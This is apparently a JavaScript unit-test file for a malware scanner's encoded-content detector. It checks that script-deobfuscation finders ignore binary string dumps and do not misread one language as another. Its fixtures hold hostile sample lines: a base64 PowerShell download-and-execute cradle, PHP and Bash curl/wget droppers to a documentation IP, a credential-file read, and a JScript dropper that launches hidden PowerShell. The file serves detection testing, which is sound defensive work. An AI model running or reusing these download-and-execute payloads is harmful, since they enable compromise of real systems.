'use strict';
// encoded-native-binary.test.js — script-syntax finders do not run on the
// string dump of a PE / ELF / Mach-O.
//
// A binary's text is unrelated strings, so `$1$2$3` format strings read as
// Bash variable concatenation and a backtick near `<?` reads as PHP
// `shell_exec`. The same text as a script must still be decoded, and an
// encoded blob inside a binary must still be found and its payload scanned
// with every finder.

const test = require('node:test');
const assert = require('node:assert/strict');
const { loadModules } = require('../helpers/load-bundle.js');

const { EncodedContentDetector } = loadModules([
  'src/constants.js',
  'src/encoded-content-detector.js',
  'src/decoders/safelinks.js',
  'src/decoders/whitelist.js',
  'src/decoders/entropy.js',
  'src/decoders/xor-bruteforce.js',
  'src/decoders/ioc-extract.js',
  'src/decoders/base64-hex.js',
  'src/decoders/zlib.js',
  'src/decoders/encoding-finders.js',
  'src/decoders/encoding-decoders.js',
  'src/decoders/cmd-obfuscation.js',
  'src/decoders/ps-mini-evaluator.js',
  'src/decoders/js-assembly.js',
  'src/decoders/bash-obfuscation.js',
  'src/decoders/python-obfuscation.js',
  'src/decoders/php-obfuscation.js',
  'src/decoders/applescript-obfuscation.js',
  'src/decoders/interleaved-separator.js',
]);

async function scan(text, formatTag, opts) {
  const d = new EncodedContentDetector(opts);
  return d.scan(text, new TextEncoder().encode(text), { fileType: '', formatTag });
}
const techniques = findings => findings.map(f => String(f.encoding || ''));
const isScriptFinding = t => /Bash|PHP|PowerShell|CMD|AppleScript|Python|JS /.test(t);

// Shapes lifted from libiconv, containerd and gcmcore.dll string tables.
const STRING_DUMP = [
  'a=x', 'b=y', 'c=z',
  'usage: %s [-f $a$b$UNSET] file',
  '<?xml version="1.0"?>',
  'run = `cat /etc/passwd`',
  'A=cu; B=rl; $A$B http://198.51.100.7/x',
].join('\n');

test('the string dump of a native binary yields no script deobfuscation', async () => {
  for (const tag of ['pe', 'elf', 'macho']) {
    const hits = techniques(await scan(STRING_DUMP, tag)).filter(isScriptFinding);
    assert.equal(hits.join(' | '), '', tag);
  }
});

test('the same text as a script is still decoded', async () => {
  const hits = techniques(await scan(STRING_DUMP, 'bash')).filter(isScriptFinding);
  assert.ok(hits.length > 0, 'expected a script finding, got none');
  const noTag = techniques(await scan(STRING_DUMP, undefined)).filter(isScriptFinding);
  assert.ok(noTag.length > 0, 'no format tag must keep every finder');
});

test('a selection-driven decode on a binary runs every finder', async () => {
  const hits = techniques(await scan(STRING_DUMP, 'elf', { aggressive: true })).filter(isScriptFinding);
  assert.ok(hits.length > 0);
});

test('an encoded blob in a binary is still found', async () => {
  const ps = 'IEX (New-Object Net.WebClient).DownloadString("http://198.51.100.7/a.ps1")';
  const b64 = Buffer.from(ps, 'utf16le').toString('base64');
  const findings = await scan('GetProcAddress\npowershell -enc ' + b64 + '\nLoadLibraryA', 'pe');
  assert.ok(techniques(findings).some(t => /Base64/.test(t)), techniques(findings).join(' | '));
});

// ── One language's finders on another language's code ───────────────────────
// Lines from marked.min.js, jquery 2.x, a uBlock scriptlet and a Chrome
// _locales/*/messages.json: a template literal is a PHP backtick, an
// aliased eval is Python, `$a=…;&($a+$b)` is PowerShell, `$'…'` with a
// `\n` in it is ANSI-C quoting.
const JS_TEXT = [
  'const run = `curl -s ${u} | sh`;',
  'var e = eval; e(code);',
  'var $a = "Inv"; var $b = "oke"; window[$a + $b];',
  '"message": "$\'\\n para:\\n \' exclui permanentemente os scripts"',
].join('\n');
const isOtherLanguage = t => /PHP|Python|PowerShell|Bash|AppleScript/.test(t);

test('a JavaScript file gets the JavaScript and generic finders, not PHP / Python / PowerShell / Bash', async () => {
  assert.equal(techniques(await scan(JS_TEXT, 'js')).filter(isOtherLanguage).join(' | '), '');
  // Each language's own file still gets its finder.
  const php = '<?php $o = `wget http://198.51.100.7/s -O /tmp/s; chmod +x /tmp/s`; ?>';
  assert.ok(techniques(await scan(php, 'php')).some(t => /PHP/.test(t)), 'php');
  const sh = "c=$'\\x63\\x75\\x72\\x6c'; $c -s http://198.51.100.7/x | sh";
  assert.ok(techniques(await scan(sh, 'bash')).some(t => /ANSI-C/.test(t)), 'bash');
});

test('ANSI-C quoting needs escapes that encode characters, not line breaks', async () => {
  const msg = '"text": "$\'\\n para:\\n \' and $\'\\t-\\t\'"';
  assert.ok(!techniques(await scan(msg, undefined)).some(t => /ANSI-C/.test(t)));
  assert.ok(techniques(await scan("x=$'\\x63\\x75\\x72\\x6c'; $x http://198.51.100.7/a", undefined)).some(t => /ANSI-C/.test(t)));
});

test('a script that starts another language\'s interpreter gets that language\'s finders', async () => {
  // A JScript dropper handing obfuscated PowerShell to powershell.exe.
  const ps = "$x = 'prefixIEXsuffix'; $y = $x.Substring(6,3); & ($y) 'arg'";
  const js = 'var sh = new ActiveXObject("WScript.Shell");\nvar cmd = "powershell -nop -w hidden -c -";\n' + ps + '\n';
  assert.ok(techniques(await scan(js, 'js')).some(t => /Variable Resolution/.test(t)), techniques(await scan(js, 'js')).join(' | '));
  // The same PowerShell with no launch in a JavaScript file is not read as PowerShell.
  assert.ok(!techniques(await scan('var s = "' + ps + '";', 'js')).some(t => /Variable Resolution/.test(t)));
});
